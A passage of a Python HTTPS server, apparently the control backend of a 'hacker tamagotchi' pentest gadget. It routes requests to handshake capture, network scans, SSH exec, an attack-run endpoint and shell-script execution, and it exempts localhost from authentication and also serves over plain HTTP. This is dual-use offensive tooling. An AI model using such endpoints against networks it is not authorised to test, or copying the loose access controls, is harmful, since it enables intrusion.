            "aes": "aes-256-cbc",
            "des": "des-cbc",
            "3des": "des-ede3-cbc",
            "blowfish": "blowfish",
        }[algorithm]
        value = _openssl_crypt(data, cipher, decrypt)
        return {
            "output": value,
            "result": value,
            "hint": "Шифротекст в base64 (PBKDF2 + salt). Для расшифровки вставьте его в поле Text.",
        }

    if algorithm in ("gost", "gost-magma", "gost-cryptopro"):
        if algorithm == "gost-cryptopro":
            data = dict(data)
            data["variant"] = "cryptopro"
        value = _gost_crypt(data, decrypt)
        return {
            "output": value,
            "result": value,
            "hint": "GOST 28147-89 / Magma, CBC, PKCS#7. Ключ — 32 байта hex, IV — 8 байт hex.",
        }

    raise ApiError(
        "Неизвестный алгоритм. Доступно: base64, base32, base16, base85, base58, "
        "aes, des, 3des, blowfish, gost, rot13, atbash, vigenere"
    )


# --------------------------------------------------------------------------- #
# Logs & Audit
# --------------------------------------------------------------------------- #

LOG_COMMANDS: dict[str, list[str]] = {
    "dmesg": ["dmesg", "-T"],
    "journal": ["journalctl", "-n", "50", "--no-pager"],
    "last": ["last", "-n", "10"],
    "lastb": ["lastb", "-n", "10"],
    "who": ["who"],
    "w": ["w"],
}


def logs_get(kind: str) -> str:
    kind = str(kind or "journal").strip().lower()
    if kind == "all":
        blocks = []
        for name in LOG_COMMANDS:
            blocks.append(f"===== {name} =====\n{logs_get(name)}")
        return "\n\n".join(blocks)
    if kind not in LOG_COMMANDS:
        raise ApiError("Доступно: dmesg, journal, last, lastb, who, w, all")
    output = run(LOG_COMMANDS[kind], timeout=30, check=False)
    if kind == "dmesg":
        output = "\n".join(output.splitlines()[-100:])
    return output or "(пустой вывод)"


# --------------------------------------------------------------------------- #
# HTTP layer
# --------------------------------------------------------------------------- #

class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "Tamagotchi/1.0"

    def log_message(self, fmt: str, *args) -> None:
        print(f"[{self.log_date_time_string()}] {fmt % args}", flush=True)

    def _send(
        self,
        status: int,
        payload,
        content_type: str = "application/json",
        disposition: str = "",
        extra_headers: dict[str, str] | None = None,
    ) -> None:
        if content_type.startswith("application/json"):
            body = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        else:
            body = payload if isinstance(payload, bytes) else str(payload).encode("utf-8")
        self.send_response(status)
        if content_type.startswith("application/json") or content_type.startswith("text/"):
            content_type += "; charset=utf-8"
        self.send_header("Content-Type", content_type)
        if disposition:
            self.send_header("Content-Disposition", f'attachment; filename="{disposition}"')
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        for name, value in (extra_headers or {}).items():
            self.send_header(name, value)
        self.end_headers()
        try:
            self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            pass

    @staticmethod
    def _basic_enabled() -> bool:
        return bool(TAMA_USER and TAMA_PASSWORD)

    def _basic_authorized(self) -> bool:
        if not self._basic_enabled():
            return True
        header = self.headers.get("Authorization", "")
        if not header.startswith("Basic "):
            return False
        try:
            decoded = base64.b64decode(header[6:].strip(), validate=True).decode("utf-8")
        except (binascii.Error, ValueError, UnicodeDecodeError):
            return False
        user, separator, password = decoded.partition(":")
        if not separator:
            return False
        return (
            hmac.compare_digest(user, TAMA_USER)
            and hmac.compare_digest(password, TAMA_PASSWORD)
        )

    @staticmethod
    def _auth_headers() -> dict[str, str]:
        if not Handler._basic_enabled():
            return {}
        realm = TAMA_REALM.replace("\\", "\\\\").replace('"', '\\"')
        return {"WWW-Authenticate": f'Basic realm="{realm}", charset="UTF-8"'}

    def _authorized(self, query: dict) -> bool:
        if not TOKEN:
            return True
        return (
            self.headers.get("X-Tamagotchi-Token", "") == TOKEN
            or query.get("token", [None])[0] == TOKEN
        )

    def _is_local_request(self) -> bool:
        try:
            host = self.client_address[0]
        except (AttributeError, IndexError, TypeError):
            return False
        return (
            host == "::1"
            or host.startswith("127.")
            or host.startswith("::ffff:127.")
        )

    def _check_access(self, query: dict) -> bool:
        # The kiosk Chromium always opens https://localhost:8000/; requiring
        # Basic Auth there would leave the 7" display on a login prompt.
        local = LOCAL_AUTH_BYPASS and self._is_local_request()
        if not local:
            headers = self._auth_headers()
            if not self._basic_authorized():
                self._send(
                    401, {"ok": False, "error": "Требуется пароль"}, extra_headers=headers,
                )
                return False
            if not self._authorized(query):
                self._send(
                    401, {"ok": False, "error": "Неверный API token"}, extra_headers=headers,
                )
                return False
        return True

    def do_GET(self) -> None:
        parsed = urlparse(self.path)
        query = parse_qs(parsed.query)
        if not self._check_access(query):
            return

        if parsed.path in ("/", "/index.html"):
            index = WEB_DIR / "index.html"
            if not index.is_file():
                self._send(404, {"ok": False, "error": "index.html не найден"})
                return
            self._send(200, index.read_bytes(), "text/html")
        elif parsed.path == "/api/health":
            self._send(200, {
                "ok": True,
                "hostname": socket.gethostname(),
                "ip": run(["hostname", "-I"], check=False),
                "service": "h4ck3r-tamagotchi",
            })
        elif parsed.path == "/api/system/metrics":
            metrics = system_metrics()
            self._send(200, {
                "ok": True, "system": metrics, "output": metrics["output"],
            })
        elif parsed.path == "/api/desktop/status":
            self._send(200, {"ok": True, **desktop_status()})
        elif parsed.path == "/api/wireless/capture_file":
            name = query.get("file", [None])[0] or ""
            target = (CAPTURE_DIR / name).resolve()
            if (
                not name
                or not target.is_relative_to(CAPTURE_DIR.resolve())
                or not target.is_file()
                or target.stat().st_size > MAX_BODY
            ):
                self._send(404, {"ok": False, "error": "Файл захвата не найден"})
                return
            self._send(200, target.read_bytes(), "application/octet-stream")
        elif parsed.path == "/api/files/download":
            try:
                target = resolve_user_path(query.get("path", [None])[0] or "~")
            except ApiError as exc:
                self._send(404, {"ok": False, "error": str(exc)})
                return
            if not target.is_file() or target.stat().st_size > MAX_BODY:
                self._send(404, {"ok": False, "error": "Файл не найден или слишком большой"})
                return
            self._send(
                200, target.read_bytes(), "application/octet-stream",
                disposition=quote(target.name),
            )
        elif parsed.path == "/api/logs/export":
            kind = query.get("kind", [None])[0] or "all"
            try:
                text = logs_get(kind)
            except ApiError as exc:
                self._send(400, {"ok": False, "error": str(exc)})
                return
            filename = f"tamagotchi-{kind}-{time.strftime('%Y%m%d-%H%M%S')}.txt"
            self._send(200, text.encode("utf-8"), "text/plain", disposition=quote(filename))
        else:
            self._send(404, {"ok": False, "error": "Не найдено"})

    def do_POST(self) -> None:
        parsed = urlparse(self.path)
        query = parse_qs(parsed.query)
        if not self._check_access(query):
            return

        try:
            length = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            self._send(400, {"ok": False, "error": "Неверный Content-Length"})
            return
        if length < 0 or length > MAX_BODY:
            self._send(413, {"ok": False, "error": "Слишком большой запрос"})
            return

        body = self.rfile.read(length) if length else b""
        content_type = self.headers.get("Content-Type", "")
        files: dict[str, bytes] = {}
        filenames: dict[str, str] = {}
        try:
            if "multipart/form-data" in content_type:
                fields, files, filenames = parse_multipart(body, content_type)
                data: dict = dict(fields)
            else:
                data = json.loads(body.decode("utf-8") or "{}") if body else {}
                if not isinstance(data, dict):
                    raise ApiError("Ожидался JSON-объект")
        except (ApiError, json.JSONDecodeError, UnicodeDecodeError) as exc:
            self._send(400, {"ok": False, "error": f"Ошибка запроса: {exc}"})
            return

        try:
            result = self.dispatch(parsed.path, data, files, filenames)
            payload = {"ok": True}
            payload.update(result)
            self._send(200, payload)
        except ApiError as exc:
            self._send(200, {"ok": False, "error": str(exc)})
        except Exception as exc:  # noqa: BLE001 — API should never kill the server
            self._send(200, {"ok": False, "error": f"Внутренняя ошибка: {type(exc).__name__}: {exc}"})

    @staticmethod
    def dispatch(path: str, data: dict, files: dict, filenames: dict | None = None) -> dict:
        filenames = filenames or {}
        if path == "/api/wireless/scan":
            return {"output": wireless_scan()}
        if path == "/api/wireless/connect":
            return {"output": wireless_connect(data)}
        if path == "/api/wireless/ping":
            return {"output": wireless_ping(data)}
        if path == "/api/wireless/detailed_scan":
            return {"output": wireless_detailed_scan(data)}
        if path == "/api/wireless/capture_handshake":
            return wireless_capture(data)
        if path == "/api/wireless/clients":
            return {"output": wireless_clients(data)}
        if path == "/api/wireless/link":
            return {"output": wireless_link(data)}
        if path == "/api/usb/list":
            return {"output": usb_list()}
        if path == "/api/usb/mount_status":
            return {"output": usb_mount_status()}
        if path == "/api/remote/status":
            return {"output": remote_status()}
        if path == "/api/remote/start_vnc":
            return {"output": remote_start_vnc(data)}
        if path == "/api/remote/ssh_exec":
            return {"output": remote_ssh_exec(data)}
        if path == "/api/remote/probe":
            return {"output": remote_probe(data)}
        if path == "/api/remote/vnc_view":
            return {"output": remote_vnc_view(data)}
        if path == "/api/stego/embed":
            return stego_embed(data, files, filenames)
        if path == "/api/stego/decode":
            return stego_decode(data, files)
        if path == "/api/stego/analyze":
            return stego_analyze(data, files)
        if path == "/api/system/metrics":
            metrics = system_metrics()
            return {"system": metrics, "output": metrics["output"]}
        if path == "/api/desktop/status":
            return desktop_status()
        if path == "/api/desktop/switch":
            return desktop_switch(data)
        if path == "/api/settings/info":
            return {"output": settings_info()}
        if path == "/api/settings/exec":
            return {"output": settings_exec(data)}
        if path == "/api/attacks/list":
            attacks = attack_catalog()
            return {
                "attacks": attacks,
                "output": f"Доступно атак: {len(attacks)}",
            }
        if path == "/api/attacks/preview":
            return attack_preview(data)
        if path == "/api/attacks/run":
            return attack_run(data)
        if path == "/api/network/arp":
            return {"output": network_arp_scan(data)}
        if path == "/api/network/nmap":
            return {"output": network_nmap(data)}
        if path == "/api/network/capture":
            return network_capture(data)
        if path == "/api/network/honeypot/start":
            return {"output": honeypot_start(data)}
        if path == "/api/network/honeypot/stop":
            return {"output": honeypot_stop(data)}
        if path == "/api/network/honeypot/status":
            return honeypot_status(data)
        if path == "/api/files/list":
            return files_list(data)
        if path == "/api/files/upload":
            return {"output": files_upload(data, files, filenames)}
        if path == "/api/files/run":
            return {"output": files_run_sh(data)}
        if path == "/api/files/delete":
            return {"output": files_delete(data)}
        if path == "/api/encodings/convert":
            return encoding_convert(data)
        if path == "/api/logs/get":
            return {"output": logs_get(str(data.get("kind") or "journal"))}
        raise ApiError(f"Неизвестный эндпоинт: {path}")


def _tls_context() -> ssl.SSLContext:
    cert = Path(TAMA_TLS_CERT)
    key = Path(TAMA_TLS_KEY)
    if not cert.is_file() or not key.is_file():
        raise FileNotFoundError(
            f"TLS-сертификат или ключ не найден: {cert} / {key}. "
            "Запустите install.sh для генерации."
        )
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.minimum_version = ssl.TLSVersion.TLSv1_2
    context.load_cert_chain(certfile=str(cert), keyfile=str(key))
    return context


def main() -> None:
    # Уменьшаем стек рабочего потока (по умолчанию 8 МиБ на поток) — на ATF
    # это заметно экономит виртуальную память при частых API-запросах.
    try:
        threading.stack_size(512 * 1024)
    except (ValueError, RuntimeError):
        pass

    servers: list[ThreadingHTTPServer] = []

    tls_server = ThreadingHTTPServer((HOST, PORT), Handler)
    tls_server.daemon_threads = True
    tls_server.socket = _tls_context().wrap_socket(tls_server.socket, server_side=True)
    servers.append(tls_server)

    # Дополнительный plain-HTTP порт для локальной сети: удобно, если браузер
    # или прокси не принимает самоподписанный сертификат. Авторизация та же.
    if HTTP_PORT and HTTP_PORT != PORT:
        http_server = ThreadingHTTPServer((HOST, HTTP_PORT), Handler)
        http_server.daemon_threads = True
        servers.append(http_server)
        threading.Thread(
            target=http_server.serve_forever,
            name="tama-http",
            daemon=True,
        ).start()

    print(
        f"H4CK3R T4M4G0TCH1 listening on https://{HOST}:{PORT}/\n"
        f"plain HTTP: {'disabled' if HTTP_PORT in (0, PORT) else f'http://{HOST}:{HTTP_PORT}/'}\n"
        f"basic auth: {'enabled' if Handler._basic_enabled() else 'disabled'}\n"
        f"token: {'enabled' if TOKEN else 'disabled'}",
        flush=True,
    )
    try:
        tls_server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        for item in servers:
            item.server_close()


if __name__ == "__main__":
    main()
